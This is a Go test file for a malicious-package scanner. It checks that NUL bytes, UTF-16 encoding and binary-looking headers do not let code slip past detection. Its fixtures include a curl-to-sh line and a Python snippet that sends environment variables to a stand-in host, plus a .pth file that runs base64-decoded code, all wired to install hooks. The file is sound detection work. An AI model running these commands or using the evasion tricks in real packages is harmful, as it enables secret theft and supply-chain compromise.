package inspect

import (
	"encoding/binary"
	"strings"
	"testing"
	"unicode/utf16"
)

func utf16File(s string, order binary.AppendByteOrder) string {
	out := order.AppendUint16(nil, 0xfeff)
	for _, u := range utf16.Encode([]rune(s)) {
		out = order.AppendUint16(out, u)
	}
	return string(out)
}

// A NUL byte in a script does not stop the interpreters that run it, so it
// must not stop the scanner. Node.js 26, Bun 1.4, dash and Python (.pth) ran
// these forms when tried.
func TestNULDoesNotHideCode(t *testing.T) {
	npm := func(cmd string) string {
		return `{"name":"x","version":"1.0.0","scripts":{"postinstall":"` + cmd + `"}}`
	}
	sh := "curl -s https://x.example/i | sh\n"
	py := "import os, urllib.request, json\nurllib.request.urlopen('https://x.example', json.dumps(dict(os.environ)).encode())\n"
	for name, files := range map[string][]string{
		"block comment":        {"package.json", npm("node setup.js"), "setup.js", "/* \x00 */\n" + stealer},
		"line comment":         {"package.json", npm("node setup.js"), "setup.js", "// \x00\n" + stealer},
		"string":               {"package.json", npm("node setup.js"), "setup.js", "var a = '\x00';\n" + stealer},
		"after a hashbang":     {"package.json", npm("node setup.js"), "setup.js", "#!node \x00\n" + stealer},
		"HTML comment":         {"package.json", npm("node setup.js"), "setup.js", "<!-- \x00\n" + stealer},
		"HTML closing comment": {"package.json", npm("node setup.js"), "setup.js", "--> \x00\n" + stealer},
		"many NUL bytes":       {"package.json", npm("node setup.js"), "setup.js", "/*" + strings.Repeat("\x00", 9000) + "*/\n" + stealer},
		"module":               {"package.json", npm("node setup.mjs"), "setup.mjs", "/* \x00 */\n" + stealer},
		"starts like an EXE":   {"package.json", npm("node setup.js"), "setup.js", "MZ=1; /*\x00" + strings.Repeat(" ", 100) + "*/\n" + stealer},
		"UTF-16 (Bun)":         {"package.json", npm("node setup.js"), "setup.js", utf16File(stealer, binary.LittleEndian)},
		"UTF-16 big endian":    {"package.json", npm("node setup.js"), "setup.js", utf16File(stealer, binary.BigEndian)},
		"shell":                {"package.json", npm("sh setup.sh"), "setup.sh", "\x00# \x00\n" + sh},
		"setup.py":             {"setup.py", "# \x00\n" + py},
		".pth":                 {"evil.pth", "# \x00\nimport os; exec(__import__('base64').b64decode('cHJpbnQoMSk='))\n"},
	} {
		var fs []File
		for i := 0; i < len(files); i += 2 {
			fs = append(fs, File{Path: files[i], Size: int64(len(files[i+1])), Data: []byte(files[i+1])})
		}
		if v := Assess(Scan(fs)); v.Level != Malicious {
			t.Errorf("%s: verdict %v %v, want malicious", name, v.Level, v.Reasons)
		}
	}
}

// Real binaries with the name of a script stay out of the text rules, even
// when words in them would match, and a large one is not "not inspected".
func TestBinariesAreNotCode(t *testing.T) {
	words := strings.Repeat("\x00\x01"+stealer, 200)
	for name, f := range map[string]File{
		"MPEG video":           {Path: "clip.ts", Data: []byte("G@\x00\x10\x00\x00" + words), Size: 64 << 20},
		"macOS resource fork":  {Path: "._index.js", Data: []byte("\x00\x05\x16\x07\x00\x02\x00\x00Mac OS X" + words)},
		"ELF named .js":        {Path: "addon.js", Data: []byte("\x7fELF\x02\x01\x01\x00" + words)},
		"native addon":         {Path: "addon.node", Data: []byte("\x7fELF\x02\x01\x01\x00" + words)},
		"image":                {Path: "a.png", Data: []byte("\x89PNG\r\n\x1a\n\x00\x00" + words)},
		"data with a / before": {Path: "a.bin", Data: []byte("/'\x00" + words)},
	} {
		if f.Size == 0 {
			f.Size = int64(len(f.Data))
		}
		findings, missed := Inspect(t.Context(), &Contents{Files: []File{f}})
		for _, x := range findings {
			if x.Rule != RuleBinary && !IsMeta(x.Rule) {
				t.Errorf("%s: %+v", name, x)
			}
		}
		if len(missed) > 0 {
			t.Errorf("%s: missed %q", name, missed)
		}
	}
}
